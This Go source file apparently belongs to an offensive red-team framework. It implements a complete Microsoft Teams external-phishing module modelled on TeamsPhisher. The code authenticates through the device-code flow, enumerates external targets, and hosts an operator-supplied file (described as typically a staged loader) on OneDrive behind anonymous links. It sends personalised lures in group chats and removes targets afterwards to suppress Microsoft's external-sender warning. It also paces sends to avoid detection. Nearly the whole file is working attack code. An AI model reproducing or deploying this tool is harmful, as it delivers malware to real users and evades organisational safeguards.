// Package teamsphish is a Go-native, no-SDK reimplementation of the Microsoft
// Teams external-phishing technique popularised by Octoberfest7/TeamsPhisher
// (T1566.001 Spearphishing Attachment, T1566.002 Spearphishing Link, over the
// Teams external-messaging channel).
//
// The technique abuses the fact that a licensed M365 tenant can message EXTERNAL
// users, combined with a client-side check that only gates the *attachment* UI —
// by hosting the file in the sender's own OneDrive/SharePoint and delivering it
// as a sharing link inside a group chat, an attachment reaches an external target
// whose tenant would normally only show a text preview. Creating the thread as a
// GROUP chat and then removing the target after delivery suppresses the
// "someone outside your org is messaging you" splash on the recipient side.
//
// This is an OPERATOR-SIDE, controller-only module: it authenticates as the
// operator's own (burner) licensed account via the OAuth 2.0 device-code flow
// and drives the Microsoft Graph API directly over net/http. It is NEVER
// imported by the rascal and dispatches nothing to a peer — like the Recon /
// VersionChecker / Initial-Access cards it is a local, phone-home-to-Microsoft
// capability. The delivered attachment is whatever the operator supplies
// (typically a staged loader), so payload generation stays out of this package.
//
// Honesty: the precise splash-suppression / attachment-IDOR behaviour is a
// MOVING TARGET — Microsoft has repeatedly tightened External Access, and
// viability depends on the target tenant's configuration (see RestGaps).
package teamsphish

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// DefaultClientID is the first-party "Microsoft Teams" public client id. Using a
// first-party id means the device-code flow needs no app registration in the
// operator's tenant. Override via Options.ClientID for a custom app.
const DefaultClientID = "1fec8e78-bce4-4aaf-ab1b-5451cc387264"

// Graph / login endpoints. Overridable (tests point them at an httptest server).
const (
	defaultLoginBase = "https://login.microsoftonline.com"
	defaultGraphBase = "https://graph.microsoft.com/v1.0"
)

// scopes requested in the device-code flow. Delegated Graph permissions covering
// user read, chat read/write, and file read/write (for the OneDrive upload).
var defaultScopes = []string{
	"https://graph.microsoft.com/User.Read",
	"https://graph.microsoft.com/User.ReadBasic.All",
	"https://graph.microsoft.com/Chat.ReadWrite",
	"https://graph.microsoft.com/ChatMember.ReadWrite",
	"https://graph.microsoft.com/Files.ReadWrite",
	"offline_access",
}

// Techniques / RestGaps mirror the honesty surface of the other initial-access
// modules (xlsxweapon, webweapon).
func Techniques() []string { return []string{"T1566.001", "T1566.002", "T1078.004"} }

func RestGaps() []string {
	return []string{
		"Requires a LICENSED M365 business account (Teams + SharePoint/OneDrive) under the operator's control — a burner tenant, with the attendant cost and attribution. Free/consumer accounts cannot send external Teams messages.",
		"The splash-suppression / attachment delivery abuses a client-side gap Microsoft has repeatedly tightened: viability depends on the TARGET tenant's External Access policy (open / allow-listed domains / blocked) and on Microsoft not having patched the current variant. Treat as best-effort, verify per engagement.",
		"The target tenant must permit external (federated / Teams-consumer) messaging at all; a tenant that blocks external chat receives nothing.",
		"Delivery lands a sharing LINK to a file in the sender's OneDrive — getting the target to open and run it is still social engineering (T1204), and the file carries normal MOTW/AMSI/EDR visibility on execution.",
		"The device-code flow is interactive: the operator must complete it in a browser (and satisfy the account's MFA). Tokens are held in memory only and are never written to disk, argv, or the audit log.",
		"Graph rate-limits and per-tenant throttling apply; large target lists should be paced (delay/jitter) to avoid 429s and anomaly detection.",
	}
}

// ── device-code auth ─────────────────────────────────────────────────────────

// DeviceAuth is the operator-facing half of a started device-code flow.
type DeviceAuth struct {
	UserCode        string `json:"user_code"`
	VerificationURI string `json:"verification_uri"`
	ExpiresIn       int    `json:"expires_in"`
	Interval        int    `json:"interval"`
	Message         string `json:"message"`
	// deviceCode is the secret half used to poll for the token — never surfaced.
	deviceCode string
}

// DeviceCode returns the opaque poll handle (kept out of JSON so it never leaks
// to the browser/log; the controller session holds it server-side).
func (d *DeviceAuth) DeviceCode() string { return d.deviceCode }

// Options configures a Client / device-code flow.
type Options struct {
	ClientID  string // default DefaultClientID
	Tenant    string // default "organizations" (any AAD tenant, no consumer)
	Scopes    []string
	LoginBase string // test override
	GraphBase string // test override
	client    *http.Client
}

func (o Options) clientID() string { return firstNonEmpty(o.ClientID, DefaultClientID) }
func (o Options) tenant() string   { return firstNonEmpty(o.Tenant, "organizations") }
func (o Options) loginBase() string {
	return strings.TrimRight(firstNonEmpty(o.LoginBase, defaultLoginBase), "/")
}
func (o Options) graphBase() string {
	return strings.TrimRight(firstNonEmpty(o.GraphBase, defaultGraphBase), "/")
}
func (o Options) scopes() []string {
	if len(o.Scopes) > 0 {
		return o.Scopes
	}
	return defaultScopes
}
func (o Options) httpClient() *http.Client {
	if o.client != nil {
		return o.client
	}
	return &http.Client{Timeout: 30 * time.Second}
}

// StartDeviceCode kicks off the OAuth 2.0 device authorization grant. The
// operator is shown UserCode + VerificationURI; PollToken then blocks until they
// complete it.
func StartDeviceCode(ctx context.Context, o Options) (*DeviceAuth, error) {
	form := url.Values{
		"client_id": {o.clientID()},
		"scope":     {strings.Join(o.scopes(), " ")},
	}
	endpoint := o.loginBase() + "/" + o.tenant() + "/oauth2/v2.0/devicecode"
	body, code, err := postForm(ctx, o.httpClient(), endpoint, form)
	if err != nil {
		return nil, err
	}
	if code != http.StatusOK {
		return nil, fmt.Errorf("devicecode endpoint status %d: %s", code, snippet(body))
	}
	var raw struct {
		DeviceCode      string `json:"device_code"`
		UserCode        string `json:"user_code"`
		VerificationURI string `json:"verification_uri"`
		ExpiresIn       int    `json:"expires_in"`
		Interval        int    `json:"interval"`
		Message         string `json:"message"`
	}
	if err := json.Unmarshal(body, &raw); err != nil {
		return nil, fmt.Errorf("parse devicecode response: %w", err)
	}
	if raw.DeviceCode == "" || raw.UserCode == "" {
		return nil, errors.New("devicecode response missing device_code/user_code")
	}
	if raw.Interval <= 0 {
		raw.Interval = 5
	}
	return &DeviceAuth{
		UserCode:        raw.UserCode,
		VerificationURI: raw.VerificationURI,
		ExpiresIn:       raw.ExpiresIn,
		Interval:        raw.Interval,
		Message:         raw.Message,
		deviceCode:      raw.DeviceCode,
	}, nil
}

// PollToken polls the token endpoint until the operator completes the device-code
// grant (or ctx is cancelled / the code expires). On success it returns a ready
// Client. authorization_pending / slow_down are handled transparently.
func PollToken(ctx context.Context, o Options, da *DeviceAuth) (*Client, error) {
	if da == nil || da.deviceCode == "" {
		return nil, errors.New("no device code to poll")
	}
	interval := time.Duration(da.Interval) * time.Second
	endpoint := o.loginBase() + "/" + o.tenant() + "/oauth2/v2.0/token"
	for {
		select {
		case <-ctx.Done():
			return nil, ctx.Err()
		case <-time.After(interval):
		}
		form := url.Values{
			"grant_type":  {"urn:ietf:params:oauth:grant-type:device_code"},
			"client_id":   {o.clientID()},
			"device_code": {da.deviceCode},
		}
		body, code, err := postForm(ctx, o.httpClient(), endpoint, form)
		if err != nil {
			return nil, err
		}
		if code == http.StatusOK {
			var tok struct {
				AccessToken string `json:"access_token"`
			}
			if err := json.Unmarshal(body, &tok); err != nil {
				return nil, fmt.Errorf("parse token response: %w", err)
			}
			if tok.AccessToken == "" {
				return nil, errors.New("token response missing access_token")
			}
			return &Client{opts: o, token: tok.AccessToken, http: o.httpClient()}, nil
		}
		// Non-200: inspect the OAuth error code.
		var e struct {
			Error string `json:"error"`
		}
		_ = json.Unmarshal(body, &e)
		switch e.Error {
		case "authorization_pending":
			continue
		case "slow_down":
			interval += 5 * time.Second
			continue
		case "expired_token", "authorization_declined", "access_denied":
			return nil, fmt.Errorf("device-code flow ended: %s", e.Error)
		default:
			return nil, fmt.Errorf("token endpoint status %d: %s", code, snippet(body))
		}
	}
}

// ── Graph client ──────────────────────────────────────────────────────────────

// Client is an authenticated Graph caller. The bearer token lives only here and
// is never logged or serialised.
type Client struct {
	opts  Options
	token string
	http  *http.Client
	// me caches the authenticated user's id/upn after the first Me() call.
	meID  string
	meUPN string
}

// NewClientWithToken wraps a pre-obtained bearer token (e.g. from a token cache
// or an out-of-band flow) as a Client.
func NewClientWithToken(o Options, token string) *Client {
	return &Client{opts: o, token: strings.TrimSpace(token), http: o.httpClient()}
}

// UserInfo is the subset of a Graph user object the phishing flow needs.
type UserInfo struct {
	ID          string `json:"id"`
	DisplayName string `json:"displayName"`
	UPN         string `json:"userPrincipalName"`
	Mail        string `json:"mail"`
	// Exists is false when the lookup 404s (target not resolvable from here).
	Exists bool `json:"-"`
}

// Me resolves the authenticated sender (id + UPN), caching the result.
func (c *Client) Me(ctx context.Context) (*UserInfo, error) {
	var u UserInfo
	if err := c.graphJSON(ctx, http.MethodGet, "/me", nil, &u); err != nil {
		return nil, err
	}
	u.Exists = true
	c.meID, c.meUPN = u.ID, u.UPN
	return &u, nil
}

// EnumUser resolves an external target by email/UPN. A 404 is not an error — it
// returns Exists=false so the caller can report "not reachable from here" per
// target without aborting a batch.
func (c *Client) EnumUser(ctx context.Context, email string) (*UserInfo, error) {
	email = strings.TrimSpace(email)
	if email == "" {
		return nil, errors.New("empty target address")
	}
	var u UserInfo
	code, err := c.graphCall(ctx, http.MethodGet, "/users/"+url.PathEscape(email), nil, &u)
	if err != nil {
		return nil, err
	}
	if code == http.StatusNotFound {
		return &UserInfo{UPN: email, Exists: false}, nil
	}
	if code != http.StatusOK {
		return nil, fmt.Errorf("user lookup status %d for %s", code, email)
	}
	u.Exists = true
	return &u, nil
}

// UploadAttachment PUTs bytes into the sender's OneDrive under /TeamsPhish/<name>
// and returns the drive item id. Uses the simple (<4 MB) upload; larger files
// would need an upload session (rest-gap).
func (c *Client) UploadAttachment(ctx context.Context, name string, data []byte) (itemID string, err error) {
	name = sanitizeName(name)
	if len(data) == 0 {
		return "", errors.New("no attachment bytes")
	}
	path := fmt.Sprintf("/me/drive/root:/%s:/content", url.PathEscape("TeamsPhish/"+name))
	var item struct {
		ID string `json:"id"`
	}
	code, err := c.graphUpload(ctx, path, data, &item)
	if err != nil {
		return "", err
	}
	if code != http.StatusOK && code != http.StatusCreated {
		return "", fmt.Errorf("upload status %d", code)
	}
	if item.ID == "" {
		return "", errors.New("upload response missing item id")
	}
	return item.ID, nil
}

// ShareLink mints a sharing link for a drive item. secure=true scopes it to the
// organization (recipient must authenticate); secure=false is an anonymous view
// link (broadest reach, the TeamsPhisher default).
func (c *Client) ShareLink(ctx context.Context, itemID string, secure bool) (string, error) {
	scope := "anonymous"
	if secure {
		scope = "organization"
	}
	req := map[string]string{"type": "view", "scope": scope}
	var resp struct {
		Link struct {
			WebURL string `json:"webUrl"`
		} `json:"link"`
	}
	path := fmt.Sprintf("/me/drive/items/%s/createLink", url.PathEscape(itemID))
	if err := c.graphJSON(ctx, http.MethodPost, path, req, &resp); err != nil {
		return "", err
	}
	if resp.Link.WebURL == "" {
		return "", errors.New("createLink response missing webUrl")
	}
	return resp.Link.WebURL, nil
}

// CreateGroupChat opens a group chat between the sender and the target user id.
// A group (not oneOnOne) chat is what lets the sender later remove the target to
// suppress the external-sender splash.
func (c *Client) CreateGroupChat(ctx context.Context, targetUserID string) (chatID string, err error) {
	if c.meID == "" {
		if _, err := c.Me(ctx); err != nil {
			return "", err
		}
	}
	member := func(userID string) map[string]interface{} {
		return map[string]interface{}{
			"@odata.type":     "#microsoft.graph.aadUserConversationMember",
			"roles":           []string{"owner"},
			"user@odata.bind": "https://graph.microsoft.com/v1.0/users('" + userID + "')",
		}
	}
	req := map[string]interface{}{
		"chatType": "group",
		"members":  []interface{}{member(c.meID), member(targetUserID)},
	}
	var resp struct {
		ID string `json:"id"`
	}
	if err := c.graphJSON(ctx, http.MethodPost, "/chats", req, &resp); err != nil {
		return "", err
	}
	if resp.ID == "" {
		return "", errors.New("chat create response missing id")
	}
	return resp.ID, nil
}

// SendMessage posts an HTML message (typically carrying the sharing link) to a
// chat.
func (c *Client) SendMessage(ctx context.Context, chatID, htmlBody string) error {
	req := map[string]interface{}{
		"body": map[string]string{"contentType": "html", "content": htmlBody},
	}
	path := fmt.Sprintf("/chats/%s/messages", url.PathEscape(chatID))
	return c.graphJSON(ctx, http.MethodPost, path, req, nil)
}

// RemoveMember drops a target from the chat to suppress the recipient-side
// external-sender warning after delivery. membershipID is the target's
// conversationMember id (from ListMembers); best-effort — a failure here does not
// undo delivery.
func (c *Client) RemoveMember(ctx context.Context, chatID, membershipID string) error {
	path := fmt.Sprintf("/chats/%s/members/%s", url.PathEscape(chatID), url.PathEscape(membershipID))
	return c.graphJSON(ctx, http.MethodDelete, path, nil, nil)
}

// member is one conversationMember as returned by ListMembers.
type member struct {
	ID     string `json:"id"`     // membership id (needed for removal)
	UserID string `json:"userId"` // aad user id
}

// ListMembers returns the chat's conversation members so the caller can find the
// target's membership id for removal.
func (c *Client) ListMembers(ctx context.Context, chatID string) ([]member, error) {
	var resp struct {
		Value []member `json:"value"`
	}
	path := fmt.Sprintf("/chats/%s/members", url.PathEscape(chatID))
	if err := c.graphJSON(ctx, http.MethodGet, path, nil, &resp); err != nil {
		return nil, err
	}
	return resp.Value, nil
}

// ── batch send ────────────────────────────────────────────────────────────────

// SendOptions drives a full phishing send to one or more targets.
type SendOptions struct {
	Targets           []string      // external emails/UPNs
	Message           string        // operator lure text (plain; link is appended)
	Greeting          string        // optional per-target greeting prefix ("Hi {name},")
	AttachmentB64Name string        // display name for the uploaded file
	Attachment        []byte        // file bytes to host + link
	SecureLink        bool          // organization-scoped link instead of anonymous
	Personalize       bool          // personalise the greeting with the target's display name
	PreviewOnly       bool          // enumerate + resolve only, send nothing
	RemoveTarget      bool          // remove the target after delivery (splash suppression)
	Delay             time.Duration // pacing between targets
}

// SendResult reports the outcome for a single target.
type SendResult struct {
	Target      string `json:"target"`
	DisplayName string `json:"displayName,omitempty"`
	Exists      bool   `json:"exists"`
	Delivered   bool   `json:"delivered"`
	ChatID      string `json:"chatId,omitempty"`
	Error       string `json:"error,omitempty"`
}

// Send runs the full flow: (once) upload the attachment + mint a link, then per
// target enumerate → create group chat → send → optionally remove. PreviewOnly
// stops after enumeration. It never aborts the batch on a single-target error;
// each result carries its own status.
func (c *Client) Send(ctx context.Context, o SendOptions) ([]SendResult, error) {
	if len(o.Targets) == 0 {
		return nil, errors.New("no targets")
	}
	results := make([]SendResult, 0, len(o.Targets))

	// Preview mode: only resolve targets, touch nothing else.
	if o.PreviewOnly {
		for _, t := range o.Targets {
			r := SendResult{Target: t}
			u, err := c.EnumUser(ctx, t)
			if err != nil {
				r.Error = err.Error()
			} else {
				r.Exists = u.Exists
				r.DisplayName = u.DisplayName
			}
			results = append(results, r)
		}
		return results, nil
	}

	// One-time: host the attachment and mint the link shared to every target.
	var link string
	if len(o.Attachment) > 0 {
		itemID, err := c.UploadAttachment(ctx, firstNonEmpty(o.AttachmentB64Name, "document.dat"), o.Attachment)
		if err != nil {
			return nil, fmt.Errorf("upload attachment: %w", err)
		}
		link, err = c.ShareLink(ctx, itemID, o.SecureLink)
		if err != nil {
			return nil, fmt.Errorf("create sharing link: %w", err)
		}
	}

	for i, t := range o.Targets {
		if i > 0 && o.Delay > 0 {
			select {
			case <-ctx.Done():
				return results, ctx.Err()
			case <-time.After(o.Delay):
			}
		}
		results = append(results, c.sendOne(ctx, t, link, o))
	}
	return results, nil
}

// sendOne performs the enum→chat→message→remove sequence for a single target.
func (c *Client) sendOne(ctx context.Context, target, link string, o SendOptions) SendResult {
	r := SendResult{Target: target}
	u, err := c.EnumUser(ctx, target)
	if err != nil {
		r.Error = err.Error()
		return r
	}
	r.Exists = u.Exists
	r.DisplayName = u.DisplayName
	if !u.Exists {
		r.Error = "target not resolvable from this tenant"
		return r
	}
	chatID, err := c.CreateGroupChat(ctx, u.ID)
	if err != nil {
		r.Error = "create chat: " + err.Error()
		return r
	}
	r.ChatID = chatID

	body := buildMessage(o, u, link)
	if err := c.SendMessage(ctx, chatID, body); err != nil {
		r.Error = "send message: " + err.Error()
		return r
	}
	r.Delivered = true

	if o.RemoveTarget {
		if members, err := c.ListMembers(ctx, chatID); err == nil {
			for _, m := range members {
				if m.UserID == u.ID {
					_ = c.RemoveMember(ctx, chatID, m.ID) // best-effort
					break
				}
			}
		}
	}
	return r
}

// buildMessage assembles the HTML chat body: optional personalised greeting, the
// operator lure text, then the sharing link (if any).
func buildMessage(o SendOptions, u *UserInfo, link string) string {
	var b strings.Builder
	greeting := strings.TrimSpace(o.Greeting)
	if o.Personalize && u.DisplayName != "" {
		name := u.DisplayName
		if greeting != "" {
			b.WriteString(htmlEscape(strings.ReplaceAll(greeting, "{name}", name)))
		} else {
			b.WriteString("Hi " + htmlEscape(name) + ",")
		}
		b.WriteString("<br><br>")
	} else if greeting != "" {
		b.WriteString(htmlEscape(greeting) + "<br><br>")
	}
	b.WriteString(htmlEscape(strings.TrimSpace(o.Message)))
	if link != "" {
		b.WriteString(`<br><br><a href="` + htmlEscape(link) + `">` + htmlEscape(link) + `</a>`)
	}
	return b.String()
}

// ── HTTP helpers ────────────────────────────────────────────────────────────

// graphJSON sends a JSON request (or nil body) and decodes a JSON response into
// out (if non-nil), treating any non-2xx as an error.
func (c *Client) graphJSON(ctx context.Context, method, path string, body, out interface{}) error {
	code, err := c.graphCall(ctx, method, path, body, out)
	if err != nil {
		return err
	}
	if code < 200 || code >= 300 {
		return fmt.Errorf("graph %s %s status %d", method, path, code)
	}
	return nil
}

// graphCall performs a Graph request and returns the status code, decoding a
// 2xx JSON body into out when provided. It does NOT treat non-2xx as an error so
// callers (EnumUser) can special-case 404.
func (c *Client) graphCall(ctx context.Context, method, path string, body, out interface{}) (int, error) {
	var rdr io.Reader
	if body != nil {
		buf, err := json.Marshal(body)
		if err != nil {
			return 0, err
		}
		rdr = bytes.NewReader(buf)
	}
	req, err := http.NewRequestWithContext(ctx, method, c.opts.graphBase()+path, rdr)
	if err != nil {
		return 0, err
	}
	req.Header.Set("Authorization", "Bearer "+c.token)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 4<<20))
	if out != nil && resp.StatusCode >= 200 && resp.StatusCode < 300 && len(data) > 0 {
		if err := json.Unmarshal(data, out); err != nil {
			return resp.StatusCode, fmt.Errorf("decode %s response: %w", path, err)
		}
	}
	return resp.StatusCode, nil
}

// graphUpload PUTs raw bytes (attachment content) and decodes the JSON metadata.
func (c *Client) graphUpload(ctx context.Context, path string, data []byte, out interface{}) (int, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPut, c.opts.graphBase()+path, bytes.NewReader(data))
	if err != nil {
		return 0, err
	}
	req.Header.Set("Authorization", "Bearer "+c.token)
	req.Header.Set("Content-Type", "application/octet-stream")
	resp, err := c.http.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if out != nil && resp.StatusCode >= 200 && resp.StatusCode < 300 {
		_ = json.Unmarshal(body, out)
	}
	return resp.StatusCode, nil
}

func postForm(ctx context.Context, cl *http.Client, endpoint string, form url.Values) ([]byte, int, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
	if err != nil {
		return nil, 0, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := cl.Do(req)
	if err != nil {
		return nil, 0, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return body, resp.StatusCode, nil
}

// ── small utilities ───────────────────────────────────────────────────────────

func firstNonEmpty(vs ...string) string {
	for _, v := range vs {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func snippet(b []byte) string {
	s := strings.TrimSpace(string(b))
	if len(s) > 200 {
		return s[:200] + "…"
	}
	return s
}

// sanitizeName strips path separators from an operator-supplied attachment name
// so it cannot escape the /TeamsPhish/ folder.
func sanitizeName(name string) string {
	name = strings.TrimSpace(name)
	name = strings.ReplaceAll(name, "\\", "_")
	name = strings.ReplaceAll(name, "/", "_")
	name = strings.TrimLeft(name, ".")
	if name == "" {
		return "document.dat"
	}
	return name
}

// htmlEscape is a minimal escaper for the chat HTML body (Graph accepts HTML
// content; we escape operator/target strings to keep the markup well-formed).
func htmlEscape(s string) string {
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;")
	return r.Replace(s)
}
